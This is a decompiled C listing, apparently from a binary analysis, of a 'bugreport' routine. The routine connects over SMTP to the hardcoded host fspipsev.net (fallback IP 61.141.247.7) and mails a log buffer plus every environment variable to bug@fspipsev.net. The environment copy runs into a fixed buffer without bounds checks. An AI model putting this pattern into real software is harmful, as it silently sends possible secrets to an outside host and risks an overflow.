/* 000178d8 bugreport */

undefined4 bugreport(void)

{
  char *__s1;
  char *__s2;
  uint *puVar1;
  char *__s1_00;
  uint16_t uVar2;
  int iVar3;
  FILE *pFVar4;
  int iVar5;
  ssize_t sVar6;
  int iVar7;
  uint uVar8;
  undefined4 uVar9;
  size_t sVar10;
  void *pvVar11;
  int iVar12;
  int iVar13;
  undefined1 local_3c;
  undefined1 local_3b;
  undefined1 local_3a;
  undefined1 local_39;
  in_addr aiStack_38 [3];
  
  iVar13 = 0;
  iVar3 = gethostaddr(DAT_00017c4c /* fspipsev.net */,&local_3c,0x10);
  if (iVar3 < 0) {
    local_3c = 2;
    local_3b = 0;
    inet_aton(DAT_00017c50 /* 61.141.247.7 */,aiStack_38);
  }
  uVar2 = htons(0x19);
  local_3a = (undefined1)uVar2;
  local_39 = (undefined1)(uVar2 >> 8);
  iVar3 = tcp_connect(0xffffffff,&local_3c,0x10);
  uVar9 = DAT_00017c5c;
  __s1 = DAT_00017c58;
  if (iVar3 < 0) {
    pFVar4 = (FILE *)_reent_stderr();
    fprintf(pFVar4,DAT_00017c54 /* bugreport: E%.03d cannot connect to server!\n */,0x4c);
  }
  else {
    iVar5 = FUN_00017848(iVar3,DAT_00017c58,DAT_00017c5c,0x50);
    if (iVar5 < 0) {
      pFVar4 = (FILE *)_reent_stderr();
      fprintf(pFVar4,DAT_00017c60 /* bugreport: E%.03d: connection error\n */,0x51);
    }
    else {
      __s1[iVar5] = '\0';
      iVar5 = strncmp(__s1,DAT_00017c64 /* 220 */,3);
      if (iVar5 == 0) {
        sVar6 = write(iVar3,DAT_00017c68 /* HELO fspipsev.net\r\n */,0x13);
        if (sVar6 < 0) {
          pFVar4 = (FILE *)_reent_stderr();
          fprintf(pFVar4,DAT_00017c60 /* bugreport: E%.03d: connection error\n */,0x5d);
          return 0xffffffff;
        }
        iVar5 = FUN_00017848(iVar3,__s1,uVar9,0x61);
        if (iVar5 < 0) {
          pFVar4 = (FILE *)_reent_stderr();
          fprintf(pFVar4,DAT_00017c60 /* bugreport: E%.03d: connection error\n */,0x62);
          return 0xffffffff;
        }
        __s1[iVar5] = '\0';
        __s2 = DAT_00017c6c /* 250 */;
        iVar5 = strncmp(__s1,DAT_00017c6c /* 250 */,3);
        if (iVar5 == 0) {
          sVar6 = write(iVar3,DAT_00017c70 /* MAIL FROM:<bug@fspipsev.net>\r\n */,0x1e);
          if (sVar6 < 0) {
            pFVar4 = (FILE *)_reent_stderr();
            fprintf(pFVar4,DAT_00017c60 /* bugreport: E%.03d: connection error\n */,0x6e);
            return 0xffffffff;
          }
          iVar5 = FUN_00017848(iVar3,__s1,uVar9,0x72);
          if (iVar5 < 0) {
            pFVar4 = (FILE *)_reent_stderr();
            fprintf(pFVar4,DAT_00017c60 /* bugreport: E%.03d: connection error\n */,0x73);
            return 0xffffffff;
          }
          __s1[iVar5] = '\0';
          iVar5 = strncmp(__s1,__s2,3);
          if (iVar5 == 0) {
            sVar6 = write(iVar3,DAT_00017c74 /* RCPT TO:<bug@fspipsev.net>\r\n */,0x1c);
            if (sVar6 < 0) {
              pFVar4 = (FILE *)_reent_stderr();
              fprintf(pFVar4,DAT_00017c60 /* bugreport: E%.03d: connection error\n */,0x7f);
              return 0xffffffff;
            }
            iVar5 = FUN_00017848(iVar3,__s1,uVar9,0x83);
            if (iVar5 < 0) {
              pFVar4 = (FILE *)_reent_stderr();
              fprintf(pFVar4,DAT_00017c60 /* bugreport: E%.03d: connection error\n */,0x84);
              return 0xffffffff;
            }
            __s1[iVar5] = '\0';
            iVar5 = strncmp(__s1,__s2,3);
            if (iVar5 == 0) {
              sVar6 = write(iVar3,DAT_00017c78 /* DATA\r\n */,6);
              if (sVar6 < 0) {
                pFVar4 = (FILE *)_reent_stderr();
                fprintf(pFVar4,DAT_00017c60 /* bugreport: E%.03d: connection error\n */,0x90);
                return 0xffffffff;
              }
              iVar5 = FUN_00017848(iVar3,__s1,uVar9,0x94);
              if (iVar5 < 0) {
                pFVar4 = (FILE *)_reent_stderr();
                fprintf(pFVar4,DAT_00017c60 /* bugreport: E%.03d: connection error\n */,0x95);
                return 0xffffffff;
              }
              __s1[iVar5] = '\0';
              iVar5 = strncmp(__s1,DAT_00017c7c /* 354 */,3);
              puVar1 = DAT_00017c80;
              if (iVar5 == 0) {
                sVar10 = *DAT_00017c80;
                if (sVar10 < 0x1001) {
                  memcpy(__s1,DAT_00017c88,sVar10);
                  uVar8 = *puVar1;
                }
                else {
                  uVar8 = sVar10 - 0x1000;
                  *DAT_00017c80 = uVar8;
                  pvVar11 = DAT_00017c88;
                  sVar10 = (DAT_00017c84 & ~uVar8) + 1;
                  memcpy(__s1,(void *)((uVar8 & DAT_00017c84) + (int)DAT_00017c88),sVar10);
                  uVar8 = 0x1000;
                  memcpy(__s1 + sVar10,pvVar11,0x1000 - sVar10);
                }
                __s1[uVar8] = '\n';
                iVar5 = uVar8 + 1;
                while( true ) {
                  __s1[iVar5] = '\n';
                  iVar12 = iVar5 + 1;
                  iVar7 = _reent_environ();
                  __s1_00 = DAT_00017dd8;
                  if (*(int *)(iVar7 + iVar13 * 4) == 0) break;
                  iVar5 = _reent_environ();
                  pvVar11 = *(void **)(iVar5 + iVar13 * 4);
                  iVar5 = _reent_environ();
                  sVar10 = strlen(*(char **)(iVar5 + iVar13 * 4));
                  memcpy(__s1 + iVar12,pvVar11,sVar10);
                  iVar7 = _reent_environ();
                  iVar5 = iVar13 * 4;
                  iVar13 = iVar13 + 1;
                  sVar10 = strlen(*(char **)(iVar7 + iVar5));
                  iVar5 = iVar12 + sVar10;
                }
                DAT_00017dd8[iVar12] = '\n';
                __s1_00[iVar5 + 2] = '\n';
                memcpy(__s1_00 + iVar5 + 3,DAT_00017ddc /* .\r\n */,3);
                pFVar4 = (FILE *)_reent_stderr();
                fwrite(__s1_00,iVar5 + 6U,1,pFVar4);
                sVar6 = write(iVar3,__s1_00,iVar5 + 6U);
                uVar9 = DAT_00017de4;
                if (sVar6 < 0) {
                  pFVar4 = (FILE *)_reent_stderr();
                  fprintf(pFVar4,DAT_00017de0 /* bugreport: E%.03d: connection error\n */,0xbd);
                  return 0xffffffff;
                }
                iVar13 = FUN_00017848(iVar3,__s1_00,DAT_00017de4,0xc1);
                if (iVar13 < 0) {
                  pFVar4 = (FILE *)_reent_stderr();
                  fprintf(pFVar4,DAT_00017de0 /* bugreport: E%.03d: connection error\n */,0xc2);
                  return 0xffffffff;
                }
                __s1_00[iVar13] = '\0';
                iVar13 = strncmp(__s1_00,__s2,3);
                if (iVar13 == 0) {
                  write(iVar3,DAT_00017de8 /* QUIT\r\n */,7);
                  FUN_00017848(iVar3,__s1_00,uVar9,0xcd);
                  close(iVar3);
                  return 0;
                }
                pFVar4 = (FILE *)_reent_stderr();
                uVar9 = 200;
              }
              else {
                pFVar4 = (FILE *)_reent_stderr();
                uVar9 = 0x9b;
              }
            }
            else {
              pFVar4 = (FILE *)_reent_stderr();
              uVar9 = 0x8a;
            }
          }
          else {
            pFVar4 = (FILE *)_reent_stderr();
            uVar9 = 0x79;
          }
        }
        else {
          pFVar4 = (FILE *)_reent_stderr();
          uVar9 = 0x68;
        }
      }
      else {
        pFVar4 = (FILE *)_reent_stderr();
        uVar9 = 0x57;
      }
      fprintf(pFVar4,DAT_00017e08 /* bugreport: E%.03d: server error: %s\n */,uVar9,DAT_00017e0c);
    }
  }
  return 0xffffffff;
}


